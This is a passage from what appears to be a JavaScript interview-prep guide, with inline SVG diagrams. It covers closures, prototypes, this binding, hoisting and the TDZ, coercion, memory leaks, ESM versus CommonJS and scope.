  <text fill="currentColor" font-size="12.5" font-weight="600" x="200" y="15" text-anchor="middle">A read walks the prototype chain</text>
  <text fill="var(--accent)" font-size="12.5" font-weight="600" x="66" y="48" text-anchor="middle">dog.eats</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="330" y="54" text-anchor="middle">dog.flies</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="130" y="60" width="140" height="44" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="200" y="78.6" text-anchor="middle">dog</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="93.6" text-anchor="middle">barks: true</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="130" y="132" width="140" height="44" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="200" y="150.6" text-anchor="middle">animal</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="165.6" text-anchor="middle">eats: true</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="130" y="204" width="140" height="44" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="200" y="222.6" text-anchor="middle">Object.prototype</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="237.6" text-anchor="middle">toString, ...</text>
  <rect fill="none" stroke="currentColor" stroke-opacity=".45" stroke-width="1.2" stroke-dasharray="4 3" x="165" y="276" width="70" height="26" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="200" y="293.1" text-anchor="middle">null</text>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="200,104 200,122"/>
  <path fill="currentColor" fill-opacity=".8" d="M200,130L195.5,122L204.5,122Z"/>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="200,176 200,194"/>
  <path fill="currentColor" fill-opacity=".8" d="M200,202L195.5,194L204.5,194Z"/>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="200,248 200,266"/>
  <path fill="currentColor" fill-opacity=".8" d="M200,274L195.5,266L204.5,266Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="208" y="122" text-anchor="start">[[Prototype]]</text>
  <polyline stroke="var(--accent)" stroke-width="2.4" fill="none" points="66,56 66,82 120,82"/>
  <path fill="var(--accent)" d="M128,82L120,86.5L120,77.5Z"/>
  <polyline stroke="var(--accent)" stroke-width="2.4" fill="none" points="66,82 66,154 120,154"/>
  <path fill="var(--accent)" d="M128,154L120,158.5L120,149.5Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="58" y="86" text-anchor="end">miss</text>
  <text fill="var(--accent)" font-size="12.5" font-weight="600" x="58" y="158" text-anchor="end">found</text>
  <polyline stroke="currentColor" stroke-opacity=".65" stroke-width="1.6" stroke-dasharray="5 4" fill="none" points="330,62 330,82"/>
  <polyline stroke="currentColor" stroke-opacity=".65" stroke-width="1.6" stroke-dasharray="5 4" fill="none" points="330,82 280,82"/>
  <path fill="currentColor" fill-opacity=".8" d="M272,82L280,77.5L280,86.5Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="337" y="86" text-anchor="start">miss</text>
  <polyline stroke="currentColor" stroke-opacity=".65" stroke-width="1.6" stroke-dasharray="5 4" fill="none" points="330,154 280,154"/>
  <path fill="currentColor" fill-opacity=".8" d="M272,154L280,149.5L280,158.5Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="337" y="158" text-anchor="start">miss</text>
  <polyline stroke="currentColor" stroke-opacity=".65" stroke-width="1.6" stroke-dasharray="5 4" fill="none" points="330,226 280,226"/>
  <path fill="currentColor" fill-opacity=".8" d="M272,226L280,221.5L280,230.5Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="337" y="230" text-anchor="start">miss</text>
  <polyline stroke="currentColor" stroke-opacity=".65" stroke-width="1.6" stroke-dasharray="5 4" fill="none" points="330,82 330,289 245,289"/>
  <path fill="currentColor" fill-opacity=".8" d="M237,289L245,284.5L245,293.5Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="337" y="293" text-anchor="start">undefined</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="322" text-anchor="middle">Borrowed on each read, never copied onto dog.</text>
</svg>
```

**Key terms**

- **Closure** — a function bundled with a reference to its surrounding lexical environment; it keeps those variables alive as long as the function is reachable.
- **Lexical scope** — scope determined by the physical nesting of code, resolved at author time, not call time.
- **`[[Prototype]]`** — the internal link from an object to its prototype; exposed via `Object.getPrototypeOf` / `__proto__`; the basis of inheritance.
- **Prototype chain** — the sequence of `[[Prototype]]` links the engine walks on a property lookup, ending at `null`.
- **`this`** — a call-site-bound reference; its value depends on how the function is invoked (default/implicit/explicit/`new`/arrow).
- **Hoisting** — declarations are processed before execution: `var` and function declarations are "moved up" (function bodies fully; `var` initialized to `undefined`); `let`/`const`/`class` are hoisted but not initialized.
- **TDZ (Temporal Dead Zone)** — the span from entering a scope to a `let`/`const` declaration, during which accessing it throws `ReferenceError`.
- **Coercion** — implicit type conversion; `==` coerces, `===` doesn't; `+` prefers string concat, most other operators prefer numbers.
- **Truthy / falsy** — the 8 falsy values (`false`, `0`, `-0`, `0n`, `''`, `null`, `undefined`, `NaN`); everything else is truthy.
- **ESM** — ECMAScript Modules: `import`/`export`, **static** (analyzable → tree-shakeable), strict mode by default, live bindings, async loading.
- **CommonJS** — Node's `require`/`module.exports`: **dynamic**, synchronous, value copies, not tree-shakeable.
- **`var` / `let` / `const`** — function-scoped + hoisted-to-`undefined` vs block-scoped + TDZ vs block-scoped + no reassignment.

**Why interviewers ask this**

These questions are cheap to ask and enormously discriminating. A closure or `this` snippet takes thirty seconds and instantly reveals depth: does the candidate *derive* the answer from the rules, or guess? Seniors explain the mechanism ("`this` is `undefined` here because it's a plain call in strict mode, and the method was detached from its receiver"); juniors say "I always use arrow functions so I don't have to think about it" — which works until it doesn't (event handlers, methods, prototypes). The loop-variable bug is a favorite because it sits at the intersection of scope *and* the event loop — a genuine two-concept question. Module questions (ESM vs CJS, tree-shaking) probe whether the candidate understands *why* their bundler behaves as it does. None of this is trivia: closures cause real memory leaks, `this` bugs cause real production errors, coercion causes real `==` bugs. Understanding the internals is what lets you debug them without flailing.

**Common confusions**

- "Closures are a special feature you opt into." — Every function is a closure; it always closes over its defining scope. It only *matters* when the function outlives that scope.
- "`this` refers to where the function is defined." — No; for normal functions `this` is set by the **call site**. Only **arrow** functions use the lexical (defining-scope) `this`.
- "`var` isn't hoisted / `let` isn't hoisted." — Both are hoisted; the difference is `var` initializes to `undefined` while `let`/`const` stay uninitialized in the **TDZ** until their declaration.
- "`==` is just `===` with type juggling and it's fine." — `==`'s coercion rules have real gotchas (`0 == ''`, `null == undefined`, `[] == ![]`); use `===` and coerce explicitly.
- "Classes are a different inheritance model from prototypes." — `class` is **syntactic sugar** over prototypes; methods still live on `.prototype`.
- "ESM and CommonJS are interchangeable." — ESM is static and tree-shakeable with live bindings; CJS is dynamic with value copies. Mixing them (`require` an ESM, `import` a CJS) has real interop rules.

**What follows from this topic**

Closures are the language-level view of the heap allocations and leak vectors in [[the-javascript-engine]]; a closure that captures a big object or a DOM node is exactly how "reachable but unused" memory accumulates. The `var`-in-a-loop bug only makes sense once you also understand the [[the-event-loop-async-js]] deferral of the callback. ESM's static structure is what makes the tree-shaking and code-splitting in the bundling/loading topics possible. And `this`/prototype fluency is the substrate under any framework: React hooks exist partly to sidestep `this`, and understanding delegation demystifies how libraries share behavior. Nail these and you stop being surprised by JavaScript.

### Q1. What is a closure? Give a practical use.

A **closure** is a function together with a reference to the **lexical environment** it was defined in. The inner function keeps access to the outer function's variables even after the outer function has returned — those variables stay alive as long as the closure is reachable.

```javascript
function makeCounter() {
  let count = 0;                 // captured by the returned function
  return () => ++count;          // closure over `count`
}
const next = makeCounter();
next(); // 1
next(); // 2  — `count` persisted, private, not global
```

Practical uses: **data privacy / encapsulation** (module pattern, private state without classes), **factory functions** and currying, **memoization** (cache in the closed-over scope), and **event handlers/callbacks** that need to remember context. The one-liner: "a closure lets a function remember and access variables from where it was created, giving you private, persistent state." The flip side is memory — see the leak question.

### Q2. What's the bug, and give three fixes.

```javascript
for (var i = 0; i < 3; i++) {
  setTimeout(() => console.log(i), 0);
}
// logs: 3, 3, 3
```

The classic loop-variable bug. `var` is **function-scoped**, so all three callbacks close over the **same single `i`**. By the time the `setTimeout` callbacks run (after the loop finishes — an event-loop deferral), `i` is `3`. Fixes:

```javascript
// 1. let — block-scoped: a NEW binding per iteration → 0,1,2
for (let i = 0; i < 3; i++) setTimeout(() => console.log(i), 0);

// 2. IIFE — capture the current value in a new scope (pre-ES6 idiom)
for (var i = 0; i < 3; i++) {
  ((j) => setTimeout(() => console.log(j), 0))(i);
}

// 3. bind the value as an argument
for (var i = 0; i < 3; i++) setTimeout(console.log, 0, i);
```

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 246" role="img" aria-label="With var three callbacks point at one variable that is 3, with let each points at its own 0, 1 and 2" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">One shared i, or one i per pass</text>
  <text x="100" y="42" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">var i</text>
  <text x="300" y="42" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">let i</text>
  <rect x="14" y="54" width="78" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="53.0" y="72.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">callback</text>
  <rect x="214" y="54" width="78" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="253.0" y="72.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">callback</text>
  <rect x="330" y="54" width="56" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="358.0" y="72.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">i = 0</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="292.0,68.0 323.0,68.0"/>
  <path d="M330.0,68.0L323.0,72.0L323.0,64.0Z" fill="var(--accent)"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="92.0,68.0 124.9,99.2"/>
  <path d="M130.0,104.0L122.2,102.1L127.7,96.3Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="14" y="98" width="78" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="53.0" y="116.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">callback</text>
  <rect x="214" y="98" width="78" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="253.0" y="116.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">callback</text>
  <rect x="330" y="98" width="56" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="358.0" y="116.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">i = 1</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="292.0,112.0 323.0,112.0"/>
  <path d="M330.0,112.0L323.0,116.0L323.0,108.0Z" fill="var(--accent)"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="92.0,112.0 123.0,112.0"/>
  <path d="M130.0,112.0L123.0,116.0L123.0,108.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="14" y="142" width="78" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="53.0" y="160.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">callback</text>
  <rect x="214" y="142" width="78" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="253.0" y="160.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">callback</text>
  <rect x="330" y="142" width="56" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="358.0" y="160.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">i = 2</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="292.0,156.0 323.0,156.0"/>
  <path d="M330.0,156.0L323.0,160.0L323.0,152.0Z" fill="var(--accent)"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="92.0,156.0 124.9,124.8"/>
  <path d="M130.0,120.0L127.7,127.7L122.2,121.9Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="130" y="96" width="56" height="32" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="158.0" y="116.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">i = 3</text>
  <text x="100" y="198" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">logs 3, 3, 3</text>
  <text x="300" y="198" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">logs 0, 1, 2</text>
  <text x="200" y="221" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">The callbacks run after the loop has finished.</text>
  <text x="200" y="238" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">By then the single var i is already 3.</text>
</svg>
```

The key insight to state: it's two concepts at once — **`var`'s function scope** (one shared variable) plus **the event loop deferring the callback** until after the loop mutated it. `let` fixes it because the spec creates a fresh binding each iteration.

### Q3. Explain the prototype chain and `[[Prototype]]`.

Every JS object has an internal `[[Prototype]]` link to another object (or `null`). When you read a property, the engine checks the object itself, then its `[[Prototype]]`, then *that* object's prototype, and so on up the **prototype chain** until it finds the property or reaches `null` (yielding `undefined`).

```javascript
const animal = { eats: true };
const dog = Object.create(animal);   // dog.[[Prototype]] === animal
dog.barks = true;

dog.barks;  // true  (own property)
dog.eats;   // true  (found on animal via the chain)
dog.flies;  // undefined (chain exhausted)

Object.getPrototypeOf(dog) === animal; // true
```

This is **delegation**, not copying: `dog` doesn't have `eats`; it borrows it. Writes, though, create an **own** property on the object (shadowing). Arrays delegate to `Array.prototype`, plain objects to `Object.prototype` (which has `null` as its prototype). This chain is what method sharing, `instanceof`, and `class` inheritance are all built on.

### Q4. How does `class` relate to prototypes?

`class` is **syntactic sugar** over the prototype system — it does not introduce a new inheritance model. Methods you define in a class body are placed on the constructor's `.prototype` object, shared by all instances; `extends` sets up the prototype chain between the two.

```javascript
class Animal {
  constructor(name) { this.name = name; }
  speak() { return `${this.name} makes a sound`; } // on Animal.prototype
}
class Dog extends Animal {
  speak() { return `${this.name} barks`; }         // on Dog.prototype
}

// Equivalent prototype wiring:
// Dog.prototype.[[Prototype]] === Animal.prototype
const d = new Dog('Rex');
Object.getPrototypeOf(d) === Dog.prototype;                 // true
Object.getPrototypeOf(Dog.prototype) === Animal.prototype;  // true
```

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 268" role="img" aria-label="The instance links to Dog.prototype, which links to Animal.prototype, then Object.prototype, then null" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">class builds a prototype chain</text>
  <rect x="14" y="30" width="210" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="22" y="50" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">d</text>
  <text x="216" y="50" text-anchor="end" font-size="11.5" fill="currentColor" fill-opacity=".85">name: 'Rex'</text>
  <text x="236" y="50" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">own property only</text>
  <rect x="14" y="82" width="210" height="32" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="22" y="102" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Dog.prototype</text>
  <text x="216" y="102" text-anchor="end" font-size="11.5" fill="currentColor" fill-opacity=".85">speak()</text>
  <text x="236" y="102" text-anchor="start" font-size="11.5" fill="var(--accent)">d.speak() stops here</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="119.0,62.0 119.0,75.0"/>
  <path d="M119.0,82.0L115.0,75.0L123.0,75.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="127" y="76" text-anchor="start" font-size="10.5" fill="currentColor" fill-opacity=".85">[[Prototype]]</text>
  <rect x="14" y="134" width="210" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="22" y="154" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Animal.prototype</text>
  <text x="216" y="154" text-anchor="end" font-size="11.5" fill="currentColor" fill-opacity=".85">speak()</text>
  <text x="236" y="154" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">shadowed by Dog's speak</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="119.0,114.0 119.0,127.0"/>
  <path d="M119.0,134.0L115.0,127.0L123.0,127.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="127" y="128" text-anchor="start" font-size="10.5" fill="currentColor" fill-opacity=".85">[[Prototype]]</text>
  <rect x="14" y="186" width="210" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="22" y="206" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Object.prototype</text>
  <text x="236" y="206" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">its prototype is null</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="119.0,166.0 119.0,179.0"/>
  <path d="M119.0,186.0L115.0,179.0L123.0,179.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="127" y="180" text-anchor="start" font-size="10.5" fill="currentColor" fill-opacity=".85">[[Prototype]]</text>
  <text x="200" y="243" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">A lookup follows the links and stops at the first match.</text>
  <text x="200" y="260" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">The methods are shared, not copied into d.</text>
</svg>
```

Differences from the raw prototype approach are mostly ergonomic/strictness: class bodies run in strict mode, methods are non-enumerable, `class` isn't hoisted (TDZ), and you must call with `new`. But under the hood it's the same `[[Prototype]]` delegation from Q3.

### Q5. What are the rules for `this` binding?

`this` is decided at the **call site** by five rules, checked roughly in priority order:

1. **`new` binding** — `new Fn()` makes `this` a fresh object.
2. **Explicit binding** — `fn.call(obj)`, `fn.apply(obj)`, `fn.bind(obj)` force `this = obj`.
3. **Implicit binding** — `obj.fn()` sets `this = obj` (the object left of the dot).
4. **Default binding** — a plain call `fn()` gives `this = undefined` in strict mode (or the global object in sloppy mode).
5. **Arrow functions** — no own `this`; they **lexically inherit** `this` from the enclosing scope, ignoring all the above.

```javascript
function show() { return this?.label; }
const obj = { label: 'A', show };
show();                 // undefined (default, strict)
obj.show();             // 'A'       (implicit)
show.call({label:'B'}); // 'B'       (explicit)
new show();             // this = new object (new)
```

The senior move is naming *which rule applies* to a given snippet, and knowing arrow functions opt out entirely.

### Q6. What does this log, and why?

```javascript
const user = {
  name: 'alice',
  greetLater() {
    setTimeout(function () { console.log(this.name); }, 0);
  },
  greetLaterArrow() {
    setTimeout(() => console.log(this.name), 0);
  },
};
user.greetLater();       // ?
user.greetLaterArrow();  // ?
```

`greetLater` does not log `'alice'` (in a browser it logs `window.name`, usually an empty string); `greetLaterArrow` logs **`'alice'`**.

In `greetLater`, the callback is a **normal function** invoked by the timer, not as a method of `user`, so its `this` is not `user` (browsers set it to `window`, even in strict mode), and `this.name` isn't `'alice'`. In `greetLaterArrow`, the arrow has **no own `this`**; it lexically captures `this` from `greetLaterArrow`, which was called as `user.greetLaterArrow()` (implicit binding → `this === user`). This is the single most common `this` bug — a method passed as a callback loses its receiver — and the reason arrow functions (or `.bind(this)`) are the standard fix for callbacks that need the surrounding `this`.

### Q7. Explain hoisting for `var`, `let`/`const`, and function declarations.

**Hoisting** means declarations are registered when the engine enters a scope, before executing it — but the three kinds behave differently:

```javascript
console.log(a); // undefined  (var hoisted, initialized to undefined)
console.log(fn()); // 'hi'    (function declaration fully hoisted)
console.log(b); // ReferenceError (let in TDZ)

var a = 1;
let b = 2;
function fn() { return 'hi'; }
```

- **`var`** — declaration hoisted, **initialized to `undefined`**; reading before the assignment gives `undefined`, not an error.
- **Function declarations** — **entire function** (name + body) hoisted; callable before its line. (Function *expressions* assigned to `var`/`let` are not.)
- **`let` / `const` / `class`** — hoisted but **left uninitialized** in the **TDZ**; any access before the declaration line throws `ReferenceError`.

The mental model: the engine does a "declaration pass" then a "run pass." `var` gets a placeholder value; `let`/`const` get a "do not touch yet" flag.

### Q8. What is the Temporal Dead Zone?

The **TDZ** is the region of a scope from its start up to the point where a `let`/`const`/`class` variable is actually declared. The binding *exists* (it's hoisted) but is **uninitialized**, so any read or write throws `ReferenceError: Cannot access 'x' before initialization`.

```javascript
{
  // TDZ for `x` starts here
  // console.log(x);  // ReferenceError
  typeof x;           // ALSO ReferenceError (not 'undefined'!)
  let x = 5;          // TDZ ends — x initialized
  console.log(x);     // 5
}
```

Why it exists: it makes `let`/`const` catch use-before-declaration bugs that `var`'s silent `undefined` hides, and it's required for `const` to be meaningful (you can't observe it before its one assignment). A notable gotcha: `typeof` on a TDZ variable **throws**, whereas `typeof` on a truly undeclared variable returns `'undefined'` — so the TDZ is stricter than "not defined yet."

### Q9. `var` vs `let` vs `const` — when do you use each?

| | `var` | `let` | `const` |
|---|---|---|---|
| Scope | Function | Block | Block |
| Hoisting | To `undefined` | TDZ | TDZ |
| Reassignable | Yes | Yes | No |
| Redeclarable in scope | Yes | No | No |
| Creates global property (top level) | Yes | No | No |

Guidance: **`const` by default**, **`let` when you must reassign**, **`var` essentially never** in modern code. `const` prevents *reassignment*, not mutation — `const arr = []; arr.push(1)` is fine because the binding still points at the same array. Block scoping (`let`/`const`) is what makes the loop-var bug (Q2) go away and prevents accidental leakage of loop counters and temporaries. `var`'s function scope, hoisting-to-`undefined`, and global-property creation are all footguns preserved only for legacy compatibility.

### Q10. `==` vs `===` — what actually happens, and which do you use?

`===` (strict equality) compares **type and value with no coercion**: different types → `false`, immediately. `==` (loose equality) applies the **abstract equality algorithm**, coercing operands toward a common type first, which produces surprising results.

```javascript
0 == '';         // true   (both coerce to 0)
0 == '0';        // true
'' == '0';       // false  (!)  — string vs string, no coercion, not equal
null == undefined; // true (special-cased)
null == 0;       // false  (null only == undefined)
NaN == NaN;      // false  (NaN equals nothing)
[] == ![];       // true   ([] → '' → 0, ![] → false → 0)
```

Because the coercion rules are non-transitive and full of edge cases, the rule is: **always use `===`** (and `!==`), and coerce **explicitly** (`Number(x)`, `String(x)`, `Boolean(x)`) when you need a conversion. The one common exception people allow is `x == null` as a concise check for "`null` **or** `undefined`." Also prefer `Object.is` for the `NaN`/`-0` edge cases (`Object.is(NaN, NaN) === true`).

### Q11. What are the falsy values, and how does truthiness cause bugs?

There are exactly **8 falsy** values; everything else is truthy:

```text
false, 0, -0, 0n (BigInt zero), "" (empty string), null, undefined, NaN
```

Note `'0'`, `'false'`, `[]`, `{}`, and functions are all **truthy**. The classic bug is using a truthiness check where you meant "is it present," conflating "empty/zero" with "missing":

```javascript
function setVolume(v) {
  if (!v) v = 50;   // BUG: volume 0 becomes 50; '' or NaN also slip through
}
// fix: check for the actual absent values
function setVolume(v) {
  if (v == null) v = 50;          // null or undefined only
  // or: v = v ?? 50;             // nullish coalescing — 0 is preserved
}
```

`??` (nullish coalescing) and `?.` (optional chaining) exist precisely to distinguish "nullish" from "falsy." Use `??` when `0`/`''`/`false` are valid values you must not overwrite, and `||` only when any falsy value should trigger the default.

### Q12. Spot the memory leak.

```javascript
function attach() {
  const bigData = new Array(1_000_000).fill('x'); // large
  const el = document.getElementById('btn');
  el.addEventListener('click', function () {
    console.log(bigData.length); // closure captures bigData
  });
}
```

The listener's callback **closes over `bigData`**, so as long as the listener is attached (and the element is alive), the million-element array can never be garbage collected — even though nothing else uses it. Attach this in a component that mounts/unmounts repeatedly and the heap climbs.

Two fixes: **capture only what you need**, and **remove the listener** on teardown.

```javascript
function attach() {
  const len = new Array(1_000_000).fill('x').length; // keep the number, drop the array
  const el = document.getElementById('btn');
  const onClick = () => console.log(len);
  el.addEventListener('click', onClick);
  return () => el.removeEventListener('click', onClick); // cleanup → both become collectable
}
```

This is the language-level face of the leak discussion in [[the-javascript-engine]]: a closure is "reachable but unused" memory. Also watch **detached DOM nodes** kept alive by such closures.

### Q13. What's the difference between ESM and CommonJS?

Two module systems with different loading semantics; ESM (`import`/`export`) is the modern standard, CommonJS (`require`/`module.exports`) is Node's legacy default.

| | ESM | CommonJS |
|---|---|---|
| Syntax | `import` / `export` | `require` / `module.exports` |
| Resolution | **Static** (analyzed before execution) | **Dynamic** (runs at call time) |
| Loading | Asynchronous | Synchronous |
| Bindings | **Live** (imports reflect later changes) | **Copies** of values at require time |
| Tree-shakeable | **Yes** (static structure) | No (dynamic) |
| Mode | Strict by default | Sloppy by default |
| `this` at top level | `undefined` | `module.exports` |

```javascript
// ESM — static, hoisted, tree-shakeable
import { debounce } from './utils.js';
export const x = 1;

// CommonJS — dynamic, can be conditional
const { debounce } = require('./utils');
module.exports = { x: 1 };
```

The front-end-relevant payoff: because ESM imports are **statically analyzable**, bundlers can **tree-shake** unused exports and **code-split** — impossible with CJS's dynamic `require`. This is why the ecosystem moved to ESM and why `"type": "module"` / `.mjs` matters.

### Q14. Why is ESM's static structure important for bundlers?

Because "static" means the bundler can determine **the entire import/export graph without running the code**. That unlocks the optimizations the loading-performance topic depends on:

- **Tree-shaking** — dead-code elimination: if `import { a } from 'lib'` never uses `b`, and `b` is a separate export with no side effects, the bundler drops `b` entirely, so it's never shipped or parsed.
- **Code splitting** — `import()` (dynamic) marks a split point; the bundler emits a separate chunk loaded on demand.
- **Scope hoisting / better minification** — knowing bindings statically lets the bundler concatenate modules and rename aggressively.

```javascript
import { debounce } from 'lodash-es'; // only debounce ends up in the bundle
// vs. CommonJS: require('lodash') is dynamic → whole library pulled in
```

CommonJS's `require` can be called conditionally, with a computed path, anywhere — so the bundler can't safely prove what's unused and must include more. The practical rule: import **named exports from ESM builds** (`lodash-es`, not `lodash`) to get tree-shaking, and use dynamic `import()` for route-level splitting. This connects language internals straight to bundle size and load performance.

### Q15. Explain scope and the scope chain.

**Scope** is the set of variables accessible at a given point in code; JS uses **lexical (static) scope** — determined by where code is *written*, not where it's called. When you reference a variable, the engine looks in the **current scope**, then the **enclosing** scope, outward through the **scope chain** to the global scope; first match wins, else `ReferenceError`.

```javascript
const g = 'global';
function outer() {
  const o = 'outer';
  function inner() {
    const i = 'inner';
    console.log(i, o, g); // resolves i (own) → o (outer) → g (global)
  }
  inner();
}
```

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 256" role="img" aria-label="Nested scopes: inner sees its own variable, then outer's, then the global one" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">The scope chain: look outwards</text>
  <rect x="14" y="30" width="372" height="180" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="26" y="50" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">global</text>
  <rect x="280" y="38" width="94" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="327.0" y="55.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">g = 'global'</text>
  <rect x="40" y="74" width="332" height="126" rx="6" fill="currentColor" fill-opacity="0.12" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="52" y="94" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">outer()</text>
  <rect x="262" y="82" width="100" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="312.0" y="99.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">o = 'outer'</text>
  <rect x="66" y="118" width="296" height="72" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="78" y="138" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">inner()</text>
  <rect x="254" y="126" width="96" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="302.0" y="143.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">i = 'inner'</text>
  <text x="78" y="176" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">console.log(i, o, g)</text>
